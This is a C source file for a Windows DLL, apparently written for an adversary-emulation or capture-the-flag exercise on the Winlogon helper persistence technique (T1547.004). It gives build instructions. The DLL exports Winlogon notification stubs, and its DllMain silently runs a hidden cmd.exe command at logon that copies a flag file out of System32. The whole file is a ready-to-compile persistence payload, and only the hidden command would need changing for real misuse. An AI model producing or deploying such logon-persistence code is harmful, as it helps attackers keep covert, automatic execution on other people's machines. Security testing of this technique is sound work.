/*
 * T1547.004 – Winlogon Helper DLL payload
 * Loaded by winlogon.exe at every user logon.
 * Compile (MinGW): x86_64-w64-mingw32-gcc -shared -o winlogon_helper.dll winlogon_helper.c
 */
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID r) {
    if (reason == DLL_PROCESS_ATTACH) {
        WinExec("cmd.exe /c type C:\\Windows\\System32\\flag_T1547_004.txt > C:\\Users\\Public\\flag.txt", SW_HIDE);
    }
    return TRUE;
}
/* Winlogon expects these exports from Notify DLLs */
__declspec(dllexport) void WnLogon(PWLX_NOTIFICATION_INFO pInfo) {}
__declspec(dllexport) void WnLogoff(PWLX_NOTIFICATION_INFO pInfo) {}
